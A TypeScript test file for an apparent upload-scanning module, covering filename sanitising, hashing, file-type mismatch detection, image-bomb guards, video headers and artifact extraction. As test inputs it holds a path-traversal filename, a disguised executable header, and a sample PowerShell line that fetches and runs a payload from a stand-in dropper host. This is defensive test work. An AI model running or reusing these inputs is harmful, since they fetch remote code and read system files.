import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import {
  computeFileHashes,
  computeShannonEntropy,
  detectFileFormat,
  extractStaticArtifacts,
  inspectImageHeader,
  inspectVideoHeader,
  sanitizeUploadedFileName,
} from '../server/fileSecurity.ts';

function makePngBuffer(width: number, height: number): Buffer {
  const sig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const ihdrLen = Buffer.alloc(4);
  ihdrLen.writeUInt32BE(13, 0);
  const ihdrType = Buffer.from('IHDR', 'ascii');
  const ihdrData = Buffer.alloc(13);
  ihdrData.writeUInt32BE(width, 0);
  ihdrData.writeUInt32BE(height, 4);
  ihdrData[8] = 8; // bit depth
  ihdrData[9] = 6; // RGBA
  const crc = Buffer.alloc(4);
  return Buffer.concat([sig, ihdrLen, ihdrType, ihdrData, crc]);
}

function makeMp4Buffer(durationSeconds: number): Buffer {
  // ftyp box
  const ftypPayload = Buffer.from('isom\x00\x00\x02\x00isommp41', 'binary');
  const ftyp = Buffer.alloc(8 + ftypPayload.length);
  ftyp.writeUInt32BE(ftyp.length, 0);
  ftyp.write('ftyp', 4, 'ascii');
  ftypPayload.copy(ftyp, 8);

  // mvhd v0 box (timescale = 1000, duration = durationSeconds * 1000)
  const mvhdBody = Buffer.alloc(24);
  mvhdBody[0] = 0; // version 0
  mvhdBody.writeUInt32BE(1000, 12); // timescale
  mvhdBody.writeUInt32BE(durationSeconds * 1000, 16); // duration
  const mvhd = Buffer.alloc(8 + mvhdBody.length);
  mvhd.writeUInt32BE(mvhd.length, 0);
  mvhd.write('mvhd', 4, 'ascii');
  mvhdBody.copy(mvhd, 8);

  return Buffer.concat([ftyp, mvhd]);
}

function testSanitizerAndHashes() {
  assert.equal(sanitizeUploadedFileName('../../etc/passwd'), 'passwd');
  assert.equal(sanitizeUploadedFileName('evil\x00file?.exe').includes('\x00'), false);
  const buf = Buffer.from('CyberGuard static test');
  const hashes = computeFileHashes(buf);
  assert.equal(hashes.sha256.length, 64);
  assert.equal(hashes.sha1.length, 40);
  assert.equal(hashes.md5.length, 32);
}

function testMagicByteAndMismatchDetection() {
  // Disguised Windows PE executable saved as invoice.pdf
  const peHeader = Buffer.alloc(128, 0);
  peHeader[0] = 0x4d; // M
  peHeader[1] = 0x5a; // Z
  const peCheck = detectFileFormat(peHeader, 'invoice.pdf');
  assert.match(peCheck.detectedType, /PE/i);
  assert.equal(peCheck.extensionMismatch, true);

  // Genuine PDF matches .pdf
  const pdfBuf = Buffer.from('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n', 'utf8');
  const pdfCheck = detectFileFormat(pdfBuf, 'report.pdf');
  assert.match(pdfCheck.detectedType, /PDF/i);
  assert.equal(pdfCheck.extensionMismatch, false);

  // Genuine PNG matches .png
  const pngCheck = detectFileFormat(makePngBuffer(800, 600), 'photo.png');
  assert.match(pngCheck.detectedType, /PNG/i);
  assert.equal(pngCheck.extensionMismatch, false);
}

function testImageDecompressionBombGuardAndVideoHeader() {
  const safePng = inspectImageHeader(makePngBuffer(1024, 768));
  assert.equal(safePng.width, 1024);
  assert.equal(safePng.height, 768);
  assert.equal(safePng.decompressionGuardPassed, true);

  // Over 8192px per side triggers decompression-bomb guard
  const bombPng = inspectImageHeader(makePngBuffer(12000, 12000));
  assert.equal(bombPng.decompressionGuardPassed, false);
  assert.ok(bombPng.guardFailureReason);

  // MP4 mvhd duration parsing
  const mp4 = makeMp4Buffer(42);
  const videoCheck = inspectVideoHeader(mp4);
  assert.equal(videoCheck.container, 'mp4');
  assert.ok(videoCheck.durationSeconds !== null && Math.abs(videoCheck.durationSeconds - 42) < 0.1);
}

function testEntropyAndArtifactExtraction() {
  const zeros = Buffer.alloc(4096, 0);
  assert.equal(computeShannonEntropy(zeros), 0);

  const randomBytes = crypto.randomBytes(8192);
  assert.ok(computeShannonEntropy(randomBytes) > 7.5);

  const sampleScript = Buffer.from(
    'powershell -enc SQBFAFgA\nInvoke-Expression http://dropper.example.com/payload.ps1\nConnect 203.0.113.55\n',
    'utf8',
  );
  const artifacts = extractStaticArtifacts(sampleScript);
  assert.ok(artifacts.suspiciousStrings.length >= 1);
  assert.ok(artifacts.extractedUrls.some((u) => u.includes('dropper.example.com')));
  assert.ok(artifacts.extractedIps.includes('203.0.113.55'));
}

function run() {
  testSanitizerAndHashes();
  testMagicByteAndMismatchDetection();
  testImageDecompressionBombGuardAndVideoHeader();
  testEntropyAndArtifactExtraction();
  console.log('PASS tests/detectionEngines.test.ts (4/4 test groups)');
}

run();
